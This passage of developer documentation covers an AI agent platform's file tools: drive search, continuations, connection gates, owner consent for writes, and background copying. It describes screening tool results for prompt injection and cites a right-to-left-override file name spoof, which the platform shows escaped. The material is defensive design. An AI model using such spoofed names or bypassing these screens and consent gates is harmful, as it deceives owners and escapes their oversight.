  mount the answer leaves out is searched alone), continued pages go per mount. For Google Drive
  (`AgentConnectionDriveScopeService::searchInsideRootsOfConnection()`, answering `AgentConnectionDriveRootSearches` of
  `AgentConnectionDriveRootSearch`, `findByRootItemId()`): Google cannot search a folder tree recursively in one query,
  so the folder roots of a connection are searched with ONE query over the connection without `parents`, and every hit
  is assigned to the root it lies under by its ancestry (`findRootOfItem()`). The conditions:
  (1) a shared drive as root is searched in one request of its own (`corpora=drive`, `searchInsideRoots()` with that
  root) and joins no group, and a rule root standing for the whole My Drive is searched alone (its own corpus);
  (2) a hit under no released root of the call is dropped before anything else — not counted, not returned, not in
  any hidden count;
  (3) a small root inside a large drive may have its hits on a later page: the search pages on within the deadline
  until every root's page is full or the provider is exhausted, else the root answers "not searched completely"
  (`isCutByDeadline`) with its continuation — never "nothing found" for a page not read;
  (4) the ancestry comes from the mirror first (the folders the store knows inside each root,
  `$knownInsideItemIdsByRoot`), the rest is read at the provider one parent after another inside the same parallel
  rounds and under the same deadline. Each root's continuation is the one `searchInsideRoots()` reads for that root
  alone (same query, same page size), so each root pages on independently. Trade-off against `parents` over the root
  and its mirrored subfolders: that would miss files in folders the mirror does not know yet; the connection-wide
  query misses nothing inside a root and costs one request per connection on the first page, plus parent reads for
  hits whose ancestry the mirror does not know.
- **Continuation:** per place its own continuation over its mounts; a mount cut inside its page keeps the page's continuation and the
  hits of it already shown (`CONTINUATION_SKIP_KEY_PREFIX`); the next call drops them (`dropShownHits()`). The model
  sees a short id (`f` + 10 letters and digits, `AgentDriveFindService::issueShortContinuation()`); the full state
  (`encodeContinuation()`) is kept per conversation for `SHORT_CONTINUATION_TTL_SECONDS` in the cache (Redis when
  configured) and read back by `resolveContinuation()`; a long token is still taken, and is issued when the cache does
  not keep the state. Override points: `storeContinuationText()`, `findStoredContinuationText()`, `getContinuationCache()`.

Request (`AgentDriveFilesFindRequestDto`): `query`, `in` (a mount or folder; the own drive also by its title alone),
`sources` (`own` = every mount that is no connected drive, `all`, or a mount by path or name; `AgentDriveMount::$isConnectedDrive`
tells them apart), `spaces` (narrows our drive to spaces, `own` = the own drive; without `sources` only these),
`inContent` (false = names only), `kinds`, `changedSince`, `changedUntil`, `createdSince`, `createdUntil`,
`uploadedBy` (`me` or a principal key), `origins` (`AgentDriveFindRequest::ORIGINS`), `minSizeBytes`, `maxSizeBytes`,
`tags`, `limit`, `continuation`, `readTop`. Without `sources` and `spaces` the setting `AI.drives.findFiles.defaultSources`
decides (`all` default, `own`; `AgentDriveFindService::findMountsOfSources()`, `resolvePlaceArgument()`). Before that
`findFiles` reads the places tolerantly (`AgentDriveFindService::normalizeSourceArguments()`, a pure static method that
answers an `AgentDriveSourceSelection`, nothing logged): quotes and a context suffix a model copied from the place lines
(from ` · ` on, a trailing ` (…)`, a leading `mount ` / `drive `; `cleanPlaceArgument()`, `stripPlaceContextSuffix()`,
`findPlaceNamedByArgument()`) are dropped; a space of ours in `sources` becomes `own` plus that space in `spaces`
(nothing beside `own` or `all`); a provider or connection alias (`google`, `gdrive`, `google drive`,
drivespaces/google-drive, the provider key or name, a connection's title; `findConnectedMountsOfAlias()`,
`PROVIDER_SOURCE_ALIASES`, `normalizeAliasText()`) becomes every mounted root of it — a store tells provider and
connection with `AgentDriveMount::$connectionProvider`, `$connectionProviderName`, `$connectionTitle` (shown in the
state line and mount list by `buildConnectionLabel()`; none set = Google Drive); a list that covers every mounted place is `all`; an entry that names nothing mounted
stays and is refused with the valid names as before; while no connected drive is mounted the refusal of a source says
that (`AgentDriveFindService::NO_CONNECTED_DRIVE_MOUNTED_MESSAGE`, `buildValidSourceNames()`, `AgentDriveMounts::hasConnectedDrive()`). The request DTO and the widget's "Search again" carry the
normalised form. A store that
cannot apply a filter names it (`AgentDriveFindResult::$unappliedFilters`): a connected drive names `uploadedBy` and
`origins`. The search filters of a connected Google Drive are `AgentConnectionDriveSearchFilters` (dates and types as `q`
operators, size applied to the answer, never `orderBy` with a fullText term).

A hit's passage line (`AgentDriveFile::buildMatchLine()`) is a window around the found word (the first
`passageHighlights` range, else `meaningMatchText`; `findMatchOffsetInPassage()`, `buildPassageWindow()`) with its page,
else the line of the found word (`findMatchedWordLine()`: `matchedLine` plus the line breaks before it).

Symbols of the side-by-side search and its filters: `AgentConnectionDriveScopeService::isSearchDeadlinePassed()`, `AgentDriveFile::MATCHED_PASSAGE_CHARACTERS_BEFORE_MATCH`, `AgentDriveFile::buildPassageWindow()`, `AgentDriveFile::findMatchOffsetInPassage()`, `AgentDriveFile::findMatchedWordLine()`, `AgentDriveFindRequest::$createdSince`, `AgentDriveFindRequest::$createdUntil`, `AgentDriveFindRequest::$inContent`, `AgentDriveFindRequest::$origins`, `AgentDriveFindRequest::$uploadedBy`, `AgentDriveFindRequest::$uploadedByMe`, `AgentDriveFindRequest::ORIGIN_AGENT`, `AgentDriveFindRequest::ORIGIN_COPY`, `AgentDriveFindRequest::ORIGIN_IMPORT`, `AgentDriveFindRequest::ORIGIN_MIGRATED`, `AgentDriveFindRequest::ORIGIN_UPLOAD`, `AgentDriveFindService::ARGUS_RECEIVE_GRACE_SECONDS`, `AgentDriveFindService::ARGUS_REQUEST_WRITE_SECONDS`, `AgentDriveFindService::CONTINUATION_SKIP_KEY_PREFIX`, `AgentDriveFindService::CUT_BY_DEADLINE_NOTE`, `AgentDriveFindService::DEADLINE_GUIDANCE_LINE`, `AgentDriveFindService::DEFAULT_MOUNT_DEADLINE_SECONDS`, `AgentDriveFindService::DEFAULT_SOURCE_VALUES`, `AgentDriveFindService::SETTING_MOUNT_DEADLINE_SECONDS`, `AgentDriveFindService::SOURCE_ALL`, `AgentDriveFindService::SOURCE_OWN`, `AgentDriveFindService::TIMED_OUT_NOTE`, `AgentDriveFindService::dropShownHits()`, `AgentDriveFindService::getDefaultSource()`, `AgentDriveFindService::resolvePlaceArgument()`, `AgentDriveMountFindOutcomes`, `AgentDriveMountSearches`, `AgentDriveStoresService::setAgentDriveMountSearchLoaders()`, `AgentFilesMCPPackage::includesConnectedDriveSource()`, `AgentFilesMCPPackage::isOwnDriveTitleArgument()`.

Symbols of the places: `AgentDriveFindService::RESULT_SET_HEADING`, `AgentDriveFindService::RESULT_SET_MORE_STATE`, `AgentDriveFindService::RESULT_SET_DONE_STATE`, `AgentDriveFindService::RESULT_SET_TIMED_OUT_STATE`, `AgentDriveFindService::CUT_AT_LIMIT_NOTE`, `AgentDriveFindService::OUR_DRIVE_PLACE_NAME`, `AgentDriveFindService::ARGUS_BODILESS_REQUEST_WRITE_SECONDS`, `AgentDriveFindService::searchMountGroupInThisProcess()`, `AgentFileSearchResult::$resultSets`, `AgentDriveSearchedPlace::$placeKey`, `AgentDriveSearchedPlace::$isConnectedDrive`, `AgentDriveFindResultSet::ofPlace()`, `AgentDriveFindResultSet::isTimedOut()`, `AgentDriveFindResultSet::setLlmLines()`, `AgentDriveFindResultSet::$hiddenHitCount`, `AgentDriveFindResultSet::$hitsOmittedForSize`, `AgentDriveFindResultSets::findByPlaceKey()`, `AgentDriveFindResultSets::collectHits()`, `AgentDriveFindResultSets::hasMore()`.

Symbols of the source selection, the continuation and the parallel run: `AgentDriveFindService::PLACE_CONTEXT_SEPARATOR`, `AgentDriveFindService::PLACE_LINE_PREFIXES`, `AgentDriveFindService::PLACE_QUOTE_CHARACTERS`, `AgentDriveFindService::PROVIDER_SOURCE_ALIASES`, `AgentDriveFindService::cleanPlaceArgument()`, `AgentDriveFindService::stripPlaceContextSuffix()`, `AgentDriveFindService::findPlaceNamedByArgument()`, `AgentDriveFindService::findConnectedMountsOfAlias()`, `AgentDriveFindService::normalizeAliasText()`, `AgentDriveFindService::buildValidSourceNames()`, `AgentDriveFindService::SHORT_CONTINUATION_PREFIX`, `AgentDriveFindService::SHORT_CONTINUATION_RANDOM_LENGTH`, `AgentDriveFindService::SHORT_CONTINUATION_TTL_SECONDS`, `AgentDriveFindService::SHORT_CONTINUATION_CACHE_KEY_PREFIX`, `AgentDriveFindService::SHORT_CONTINUATION_UNKNOWN_MESSAGE`, `AgentDriveFindService::isShortContinuation()`, `AgentDriveFindService::resolveContinuation()`, `AgentDriveFindService::GROUPED_SEARCH_KEY_PREFIX`, `AgentDriveFindService::NOTHING_FOUND_NOTE`, `AgentDriveFindResult::$nothingFoundNote` (a place searched without a hit worth showing: named "searched, nothing found (…)", never refused), `AgentDriveFindService::searchMountInThisProcess()`, `AgentDriveInProcessMountSearch` (one in-process mount as a search of the parallel run), `AgentDriveFiberAwareHttpHandler` (the Guzzle handler that suspends a search fiber), `AgentDriveFiberHttpRequest` (the request a fiber hands to the round), `AgentDriveMount::$connectionProviderName`, `AgentDriveMount::$connectionTitle`, `AgentDriveMount::buildConnectionLabel()`.

The steering of the model (description, `@example`s, skill Agent.Files) is checked by `FindFilesDescriptionTest` and,
against a real model, by the live test `tests/Live/FindFilesSourceSelectionLiveTest.php` (group `live`, needs
`AI_MODEL_CALLS_OPENROUTER_API_KEY`, the model from the variable `FindFilesSourceSelectionLiveTest::MODEL_ENV_NAME` names, default `openai/gpt-6-luna`).
It checks the arguments after `normalizeSourceArguments()` (`FindFilesSourceSelectionLiveTest::normalizeArguments()`)
and reports the raw ones beside them; its calls go to the provider directly, not through the AI usage ledger. On
PHPUnit 9 (no attributes) `FindFilesSourceSelectionLiveTest::runAllCases()` runs it without PHPUnit (docblock of the test).

Places of `in` (`AgentDriveStoresService::resolveDrivePath()`): `drivespaces/<mount name>/…` (case-insensitive when
one mount matches); the own drive also as `drivespaces/<its title>` (the whole title or its last part after ` · `,
`AgentDriveStoresService::isTitleOfMount()`), its paths keep no prefix; `drivespaces` alone in `findFiles` searches every
place (the same as no `in`, with a note), in `listFiles` it lists the mounts; elsewhere it is refused with the list of
mounts (the own drive named by its title). A mount name nothing matches is asked of the stores before it is refused
("Named mounts" above). `findPlaceInQuery()` takes a word naming a mount or the own drive's title as
`in` (`buildPlaceArgument()`); a query that is only such a name answers no hit with the `listFiles` hint.

Places a store does not mount for the call (0.21.6): `AgentDriveStoresService::findMountsOfCall()` keeps the omission
notes of every store (each text once, `AgentDriveMounts::$omissionNotes`). They speak to the model, so they go into the
platform note beside the screened result as `Not mounted here: <note>` (`buildOmissionNoteLines()`): with every
`listFiles` answer, and with a `findFiles` answer that found nothing and names no skipped connected drive (below). A
refused `in` and the other tools do not name an omitted place. `listFiles` puts its compute hint there too
(`AgentDriveFilesMcpResponseDto::addGuidanceLine()`).

Connected drives the gate refuses (0.26.3): a `findFiles` over every place (no `in`, or `drivespaces`) names each
connected drive it leaves out, never silently, where a resolver serves connected drives
(`AgentDriveStoresService::servesConnectedDrives()`) and the connections are switched on.
`AgentConnectionOperationsService::findSkippedConnectionDrivesOfCall()` takes every connection the acting account
reaches that is CONNECTED and offers FILES in its settings but has FILES at OFF in this call's reach (in an evaluation
case's workspace FAKE connections only), and runs it into the gates of a connection read (`requireLevel()`, which
asks `requireAudienceFits()` first): in a conversation others read, a connection without access here is refused by
the audience gate (its owner sees `ContinueInPersonalSpace`; a shared chat thread shows no button), otherwise the
level gate refuses (its owner sees `ExtendConnectionPermission`); anyone else gets the reason only, and the refusal is
audited like a refused read. Nothing of the drive is read. Each one is an `AgentDriveSkippedConnectionDrive` of
`AgentDriveSkippedConnectionDrives`: the fact goes into the result's `note` (`Not searched here: the connected drive
"<name>" (<reason>).`, `buildResultLines()`), the gate's refusal with what helps and whether a button is shown into
the platform note (`buildGuidanceLines()`). A failure of the check leaves the list empty (logged), never the search.
`findFiles` stays `MCPToolParallelSafe`: a parallel call (a fork-join child,
`AgentToolCallProvenance::$isInParallelToolCallChild`, set from `AgentToolCallExecutionService::$executesInForkedChildProcess`
by the child command) writes no conversation row, so the gate writes no button there
(`AgentConnectionOperation::$isOwnerButtonWithheldInParallelCall`). The drive is still named with its reason, and the
line ends `; ask again on its own to get the button` (`AgentDriveSkippedConnectionDrive::BUTTON_WITHHELD_IN_PARALLEL_CALL_HINT`);
the platform note says no button is shown and that `findFiles` alone in a response shows it. A call that runs inline
writes the button as described. A search with `in` naming one place names no skipped drive. The other parallel-safe
reads (`listFiles`, `readDocument`, `readDocuments`) that run into a connection gate in a child get the gate's text
without a button and no "ask again" hint (the writers of `AgentConnectionOperationsService` write nothing in a child;
references/agent-connections.md, "Outward steps"). The hint is shown for the connection's owner only, and only where
the same call on its own would write the button: not where it is already shown for this owner message, nor in a chat
thread, a delegation child, on the phone line or in an evaluation harness call
(`AgentConnectionOperationsService::wouldWriteWidgetOncePerOwnerMessage()`).

An unrelated drive gets no button (0.30.0): when another connected drive is searchable in the same call (its FILES
level here is not OFF), the request is served by that drive, so no skipped drive gets a button either
(`AgentConnectionOperation::$withholdsOwnerButtons`, which `appendOwnerWidgetOnce()` honours). The drive is still
named with its reason (`AgentDriveSkippedConnectionDrive::$isLeftOutBesideSearchedDrives`); the platform note says no
button is shown and to bring the drive up only when the asked files lie there. Only when no connected drive can be
searched is the refused one the drive the request needs, and its owner gets the button as above.

No card beside found files: a broad search that found files elsewhere (the own drive, a mount;
`findSkippedConnectionDrivesOfCall($callProvenance, $isAnswerFoundElsewhere, $searchWords)`, called by `findFiles`
through `AgentFilesMCPPackage::findSkippedConnectionDrivesOfSearch()` with `!hits->isEmpty()`; the older
`AgentFilesMCPPackage::findSkippedConnectionDrives()` keeps its signature and delegates with the defaults, but
`findFiles` no longer calls it: a host override of the old method compiles and changes nothing; override
`findSkippedConnectionDrivesOfSearch()` to change `findFiles`) writes no card for a skipped connection either — no `ConnectionPermissionRefusal`, no
`ContinueInPersonalSpace`, no `ExtendConnectionPermission` (`withholdsOwnerButtons`). The result still says
`Not searched here: …`; the platform note says files were found elsewhere, to answer from them and to bring the drive
up only when the asked files lie there (`AgentDriveSkippedConnectionDrive::$isLeftOutBesideFoundFiles`). The card
stays when the search found nothing, and always for a connection the request names (an explicit target:
`AgentConnectionOperationsService::isConnectionNamedInRequest()` — its display name, also without a trailing part in
brackets, or its address in the owner's message or the search words). `findFiles` is the only broad reader over
every drive; the connection tools take one connection each and keep their cards.

Showing the hits: a `findFiles` answer with hits carries the ready `FileSearchResults` block bound to its call, and
its structured result (`AgentFileSearchResult`: places searched and skipped, duration, time, one result set per place
with the ranked hit fields) is stored with the call; the widget reads it with the viewer's rights, "Search again" runs
the call's arguments anew and the "More" of a set reads the next page of that place alone
(`AgentFileSearchResultsService`; widgets skill › references/file-search-results.md).

Folder questions: "where are the files", "which folder", "show me the folder" are answered with one short line AND the
folder card, `showFiles` with the folder's reference or path (a folder row of `DriveFiles` shows its entries); skill
`Agent.Files`. An evaluation template with two phrasings: `templates/files/Agent.Files.json` of this skill.

Words and filters: `query` may be empty when `in` or a filter is given; kinds without words list every such file of the
place (the finder of the ddd-clouddrive package sends the kinds to the service). `*.json` in the query is an extension
search: the finders of the ddd-clouddrive package split such words off (its DriveNameQuery) and keep
only files with that ending; a store without that support searches the literal word.

The platform's guidance is the platform note, never the result (0.21.0): the injection screening reads only the
result and removed a whole "nothing found" answer for the instructions in it. `AgentDriveFindAnswer::$guidanceLines`
go to `AgentDriveFindMcpResponseDto::setGuidanceLines()`, and `buildPlatformNoteForModel()`
(`MCPToolResponsePlatformNoteProvider`) sends them after the result, with `MORE_HITS_GUIDANCE_LINE` ("call findFiles
again with the continuation in the heading of that place; it pages that place only") when a place has more. Since 0.21.6 the guidance holds the next steps of the file hits
(`buildNextStepLines()`: "Next, in ONE round: readDocument …", sheets, pictures, "To show them: showFiles …"), the
compute hints (`buildComputeHint()`: the sandbox for many files of one type, `buildSandboxHint()`, or ONE
`readDocuments` for a connected drive, `buildBatchReadHint()`), also those of an expanded folder hit, and the end line.
They name references, folder paths and extensions that the result names too, so the screening of the result covers
them, and a removed result drops its note. The result keeps the place lines, the hits, the first level of a folder hit
(`Inside <folder>/: …`), the first page of a single file hit, what was left out and the bare `continuation: <token>`
line. A fruitless search's note carries the stop rule: search again ONCE with one word (or `listFiles` the folder); if
that finds nothing either, the file is not there — say so and stop. `listFiles` gives its compute hint beside the
result too (`AgentDriveFilesMcpResponseDto::addGuidanceLine()`, platform note).

The other tools of `Agent.Files` follow the same rule (0.23.1). `showFiles` is a READ tool without a trust declaration,
so its result is screened (it names drive files, and a file name may come from a third party): the result states only
what happened (`AgentFilesMCPPackage::SHOW_FILES_SHOWN_LINE` or `SHOW_FILES_NOT_WRITTEN_LINE`, the shown files, the
paths not found); "write one short line, do not list or link them again" (`SHOW_FILES_GUIDANCE_LINE`) and the dictation
note of a card that reached no chat (`ConversationWidget::buildDictationNote()`, the widget block included) are the
platform note. Before, the screening read that line as an instruction aimed at an AI and removed the result, and the
model marked the plan item blocked although the card was shown. `viewImages` gives `VIEW_IMAGES_READING_LINE` as its
platform note (the executor adds the reading rule that fits), `readDocuments` its "more of one document" line
(`AgentDriveDocumentsMcpResponseDto::addGuidanceLine()`). `showFiles` is not declared trusted
(`MCPToolReturnsTrustedContent`): that declaration is for content the platform vouches for, and a file name is not.
The rest followed: the `findFiles` hint for a mount named as words ("… is a mounted drive …: list it with listFiles",
`buildMountNameHint()`) is a guidance line; a place that does not apply a filter or cannot be searched is a fact in the
notes ("… does not filter by …", "Not searchable here: …") with `AgentDriveFindService::UNAPPLIED_FILTERS_GUIDANCE_LINE`
/ `PLACES_WITHOUT_SEARCH_GUIDANCE_LINE` as guidance; `listFiles` ends a page on the fact `more: cursor "<x>"` and its
note says how to read on (`AgentDriveFilesMcpResponseDto::NEXT_PAGE_GUIDANCE_LINE`); `viewImages` names a picture it
could not show as `<path> NOT shown.` and gives the reason (which may carry advice, "Check the path with listFiles") in
its platform note — when no picture was shown the call fails with the reasons, and a failure is never screened.

## Reading documents (readDocument, readDocuments, viewDocumentPages)

`readDocument` reads one document page by page and names the next page. `readDocuments` reads SEVERAL in one call
(`AgentDriveDocumentsReadRequestDto::$paths`):

- at most `AI.documents` `maxDocumentsPerRead` paths (default 20, `AgentDocumentSettings`); more → 400 that says how to
  split;
- each document from page 1, answered as `readDocument` answers it; they share `maxCharactersPerRead`, each gets at
  least `MIN_CHARACTERS_PER_DOCUMENT` (2 000) characters; the note names `readDocument` with `fromPage` for more of one;
- a document that cannot be read (not found, refused, provider failure) gets its own failure line and never stops the
  others;
- `enabled` false refuses the call (403).

Both are `MCPToolParallelSafe` and `MCPToolReturnsUntrustedContent`. `viewDocumentPages` shows PDF pages as images
(`MCPToolImageBudget` 12, capped by `pageImages.maxPerCall`). The extraction and its config: SKILL.md, section
"Documents".

## copyFiles

`AgentFileTransfersService` plans the copy: sources and target resolved, a folder expanded into its files with the
structure kept, at most `AI.drives.copyFiles.maxItems` (default 200, `AgentFileTransfersService::getMaximumInlineParts()`) parts and
`AI.drives.copyFiles.maxFolderDepth` (default 12) folder levels; above the cap nothing
starts and the refusal names the way out. One consent for the whole plan where the target mount is
`WRITE_WITH_CONSENT` (sources a `AgentDriveSavePrecheck` refuses are never put to the owner); the consent reservation
is marked used only when a file was saved, else released. The store decides each file (rights, flow rule, revision).
Empty folders of a copied folder (no file part would make them) are `AgentFileTransferPlan::$emptyFolderPaths` (they
count toward the item cap): a store that implements `AgentDriveFolderTarget::ensureDriveFolder()` makes them (the answer's
`createdFolderPaths`, the summary "N empty folder(s) made"), a store without it names them as left out; into a
`WRITE_WITH_CONSENT` mount empty folders alone are named as left out (no yes for folders only). The consent step is
the call's own: the tool description tells the model to call `copyFiles` with the whole order and never to ask with
`askOwner` before it (rule 7 of `Agentic.md`; reference asking-the-owner-a-closed-question).

### A large copy runs in the background

A copy of more than `AI.drives.copyFiles.backgroundAboveItems` files (default 5, `0` = never;
`AgentFileTransfersService::isLargeEnoughForBackground()`) into our own drive spaces does not hold the turn. The turn
plans every target and asks the owner's ONE yes as before; then the targets that may run now (no yes missing, no
connected-drive target) are handed to ONE background job (`AgentToolCallBackgroundJobsService::continueCallAsBackgroundJob()`,
kind `tool.call`, limit `AI.drives.copyFiles.backgroundLimitSeconds`, default 1800 s) and the call answers at once:
each handed target `AgentDriveCopyTargetResult::STATUS_IN_BACKGROUND` (`AgentFilesMCPPackage::COPY_IN_BACKGROUND_TARGET_NOTE`),
the lead `AgentFilesMCPPackage::COPY_IN_BACKGROUND_ANSWER_LEAD` and the job's detached text
(`AgentToolCallBackgroundJobsService::buildContinuedInBackgroundAnswer()`). The yes counts as used. A target into a
connected drive keeps its own step in the turn. Where no job may start (an evaluation, the console, a sub-agent, a
stored step's click, a parallel child) or the copy is small, the turn copies as before.

The worker runs `copyFiles` with the handed orders and the provenance flag
`AgentToolCallProvenance::$isBackgroundContinuationOfTurnCall` (`AgentFilesMCPPackage::copyFilesAsBackgroundContinuation()`):
nothing is asked again, every target is planned again, its files are copied in slices of at most
`AgentFileTransferSlicesService::MAX_FILES_PER_SLICE` (3) files of one folder (`AgentFileTransferSlice`,
`AgentFileTransferSlices`; files of one name stay in one slice), at most `AI.drives.copyFiles.parallelTransfers`
(default 4, 1 … 8, `AgentFileTransferSlicesService::getParallelTransfers()`) side by side, each in a console process of
its own: `app:agent:copy-files-slice <job>` (`AgentCopyFilesSliceCommand`, hidden; the slice as JSON on its input, its
result as the one line `AgentFileTransferSlicesService::SLICE_RESULT_LINE_PREFIX` + JSON,
`encodeSliceResultLine()` / `decodeSliceResultOfOutput()`; `runSliceOfJob()` builds the job call's provenance with
`AgentToolCallBackgroundJobsService::buildProvenanceOfJobCall()`). Side by side only with the console script of the
child processes (`AI.agentToolCallChildProcess`); without it the slices run one after the other in the worker
(`runSliceInThisProcess()`). The target folders are made once before slices run side by side
(`AgentDriveFolderTarget::ensureDriveFolder()`). Each slice is the same store call the turn made
(`AgentDriveStore::saveDriveFiles()` with fewer files): a store's per-file flow — a file written and released later by
its scan included — is unchanged. A store that writes into a remote service keeps the concurrent writes of all slices
within its own budget (ddd-clouddrive: its host write slots).

**Progress.** After every slice `AgentFileTransferProgress` (per target `AgentFileTransferTargetProgress`: planned,
copied, refused, failed; the last problem) is recorded as the job's live note
(`AgentToolCallBackgroundJobsService::recordProgressOfRunningBody()` → `AgentBackgroundJobsService::recordProgressOfRunningJob()`,
`AgentFileTransferProgress::buildProgressNote()`: `12 of 45 files done (10 copied, 1 refused, 1 failed) · customer-a/Plans 9/9 ·
customer-b/Plans 3/36 · last problem: …`). The owner reads it on the job's line in the chat, the agent in
`check_delegations`. The end is the job's notification, then the result row: per target COPIED, NOTHING_COPIED,
REFUSED or FAILED with every refused and failed file and its reason
(`AgentFilesMCPPackage::buildTargetResultOfSlices()`; a target into a connected drive inside the job is refused with
`GATED_TARGET_IN_BACKGROUND_REFUSAL`).

**Stop and limit.** A stop of the job (the owner, the agent, the turn's stop) is read between slices
(`AgentToolCallBackgroundJobsService::isRunningBodyStopped()`): the running slice processes are stopped, the rest is left
out (`AgentFileTransferSlicesService::SLICE_STOPPED_REASON`), the answer says what arrived. The job's limit throws into the
wait loop; the processes are stopped on the way out and the answer so far rides on the limit's failure.

Symbols: the settings `AgentLimitSettings::COPY_FILES_BACKGROUND_ABOVE_ITEMS`, `AgentLimitSettings::COPY_FILES_BACKGROUND_LIMIT_SECONDS`,
`AgentLimitSettings::COPY_FILES_PARALLEL_TRANSFERS` with their defaults `AgentFileTransfersService::BACKGROUND_ABOVE_ITEMS`,
`AgentFileTransfersService::BACKGROUND_LIMIT_SECONDS`; the empty folders of a sliced copy
`AgentFileTransfersService::makeEmptyFoldersOfPlan()`; the refusal `AgentFilesMCPPackage::GATED_TARGET_IN_BACKGROUND_REFUSAL`;
the answer text `AgentToolCallBackgroundJobsService::CONTINUED_IN_BACKGROUND_ANSWER`; the job of the running body
`AgentToolCallBackgroundJobsService::findJobOfRunningBody()`; the provenance of a slice process
`AgentToolCallExecutionService::buildProvenanceOfStoredToolCall()`.

**Several targets in one call (`copies`).** `AgentDriveFileSaveRequestDto::$copies` (`AgentDriveCopyOrders` of
`AgentDriveCopyOrder` `{paths, to}`) replaces `paths` + `to` (both at once is a 400; the single form is unchanged and
answers as before). At most `AI.drives.copyFiles.maxTargets` (default 10, `AgentFileTransfersService::getMaximumCopyTargets()`) targets;
the item cap (default 200 files and empty folders) holds over all targets together (above it nothing starts). Entries whose `to` is the same after
normalisation (`AgentDriveCopyOrder::getNormalizedTarget()`: trimmed, repeated slashes collapsed, no outer slashes) are
merged first into ONE target with the paths of all of them, each path once (`AgentDriveCopyOrders::buildOrdersMergedByTarget()`;
entries without `to` or without paths stay apart); the cap counts the merged target, the result lists it once and the
summary names how many entries were merged. Each target is planned on its own: a target refused while planning
(unknown, read-only, no `paths`) is that target's result; any other error while planning or in the save precheck
(`AgentDriveSavePrecheck`) makes that target `FAILED` (reported through the issues log, never put to the owner, never
run), and the others go on. The targets the tool
asks a yes for (`AgentFileTransferPlan::needsOwnerConsentOfTheTool()`, after the save precheck) share ONE consent step:
one such target reads as the single form's step; several read
`OwnerConsentStepTexts::COPY_FILES_SEVERAL_TARGETS_LINE_MESSAGE` (`copy %fileCount% file(s) into %targetCount% places:
%targetList%`, each place `path (space): n file(s), seen by <audience>`, the audience `AgentDriveMount::$audienceDescription`
or "the people of that space"; the list is a value, shown as it is) with
`COPY_FILES_SEVERAL_TARGETS_CONSEQUENCE_LINE_MESSAGE`; the target key binds every target path with its sorted sources.
Targets that need no yes of the tool are copied right away, also while the step waits. While the step is decided the
call's arguments (`AgentToolCallProvenance::$toolArguments`) are the orders of exactly the targets under it, whenever
other targets of the call run outside it: a stored step (the owner's click) copies only those, never the other targets
again; a gated target runs with only its own order for the same reason. The answer carries one
`AgentDriveCopyTargetResult` per target in `AgentDriveFilesMcpResponseDto::$targets` (an `AgentDriveCopyTargetResults`; `COPIED`, `NOTHING_COPIED`,
`REFUSED`, `WAITING_FOR_OWNER`, `FAILED` — an internal error of one target while planning, prechecking or copying is
reported through the issues log and never stops the others), the summary line in `note`. The yes of the step is
concluded once: used (`OwnerConsentsService::markConsentUsed()`) when any target under it may have been written — copied,
failed, or refused by an exception during the write (an unknown outcome counts as used, as in the single form) —, released
only when every target under it ended `NOTHING_COPIED` (the store wrote nothing). A step refused for this run
(`OwnerConsentReservation::isRefusedWithoutOwnerQuestion()`: refused under a mandate, or not covered by the approved order
of a schedule) waits for nobody: its targets are `REFUSED` with the reason, and the note says so without a call to make
again. Nothing ran in the call (every target with entries waits for the yes):
the gate refusal of the single form, its text followed by the other targets' outcome. Something ran: a normal answer
whose note says which targets wait (or, for a step refused for this run, which are refused and why) — for a stored step "NOT DONE YET … do NOT call copyFiles again for these targets"
(`AgentFilesMCPPackage::buildWaitingTargetsText()`), else the call to make once the owner said yes, with exactly the
waiting targets.

A gated target (a connected drive, `AgentDriveTransferTarget`) asks its own one yes in the connection gate with
account, connection, drive and target named; the batch runs as the step `STEP_COPY_BATCH`
(`AgentConnectionDriveStepsService`, at most `AI.agentConnections.operationLimits.driveCopyMaxParts`, default 50); the plan's empty folders go as folder parts
(`{name, folderPath, isFolder: true}`, made or found there, answered in `AgentConnectionSendResult::$folderLines`). A source of the SAME connection is copied by
the provider when the adapter implements `CopyingDriveAgentConnectionAdapter` (no byte passes the server); otherwise
the bytes are downloaded and uploaded again, opened right before the write by an `AgentConnectionStepContentSource`
(tag `ai.connections.step_content_source`, a step carries only a `contentReference`).

## Writes on a connected drive (renameFile, moveItem, trashDriveItem, createFile)

`renameFile`, `moveItem` and `trashDriveItem` run through `runDriveWrite()`: the item is checked against the released
roots before the question and again when the step runs. `createFile` checks its `parentFolderId` against the released
folders of the connection and of its release (`findAllowedFolderIds()`) and takes it in every form of
[references](#references-and-bare-provider-ids). All four end in `runOutwardStep()` (level, the place level, stage
guard, limits, then the owner's consent or an approval request). The level of the place the item and its target folder
lie in decides whether the write is refused, asked or done without a yes: [The level of a place](#the-level-of-a-place).

**The owner-consent step of a file write** is named in the owner's terms, read from the provider
(`AgentConnectionOperationsService::applyFileConsentLines()`, place `AgentConnectionFileTargetPlace`): a new text
file → `create the text file "<name>" with the text "<text, first 300 characters>" in the drive "<drive>"` (or `the
folder "<path>" of the drive "<drive>"`), consequence `the new file stays in that drive until someone deletes it`;
trash (`move "<name>" from <folder> to the trash`), rename (`rename "<name>" in <folder> to "<new name>"`) and move
(`move "<name>" into <target folder>`) name the item by its current name at the provider, each with its own
consequence (restorable from the trash; only the name changes; no longer in its current folder). The lines land on
`AgentConnectionOperation::$consentStepLine` / `$consentConsequenceLine` (null = the approval summary, and the
recipients or the approval content, as before; a host's own connection step may set them the same way). The place is
read from the provider once per operation (`resolveFileTargetPlace()`, kept on `AgentConnectionOperation::$fileTargetPlace`;
`AgentConnectionFileTargetPlace::describeFolder()` and `getPlaceNames()`), also for the target line
(`buildFileTargetLine()`). The text is named up to `CONSENT_FILE_TEXT_CHARACTERS` (300), longer with `…`. The approval
request keeps its `approvalSummary` with the `Where: account … · drive … · target …` line. Any other file step (the
document tools, a binary write) uses the approval lines.
A folder id and a "consequence" that was the file's text could never be matched by the consent check (0.09–0.68
"step explained" on a clear explanation and yes). Evidence: a new text file (text up to
`MAXIMUM_SHOWN_FILE_TEXT_CHARACTERS`, 600) whose name, whole text and drive or innermost folder name stood in the
agent's own text or in the question of its own `askOwner` widget before the owner's answer is the shown content
(`findShownFileContentMessageIndex()`, reached through `findShownContentMessageIndex()` for every step that is no mail;
compared lower-case with collapsed whitespace, without markdown marks and without quotation marks of any language,
`stripQuotationMarks()`; the newest such row wins): the step counts as explained, the owner's yes stays the decision
model's call.

**Names with unsafe characters.** A name of a connected drive can hold characters that reverse or hide text
(a file named Invoice<U+202E>fdp.exe reads Invoiceexe.pdf). The package uses Core's `UnsafeNameCharacters` (the rule of the
drive packages, `mgamadeus/ddd` ^3.63.0):

- **Shown escaped.** Every name and path the owner reads is passed through
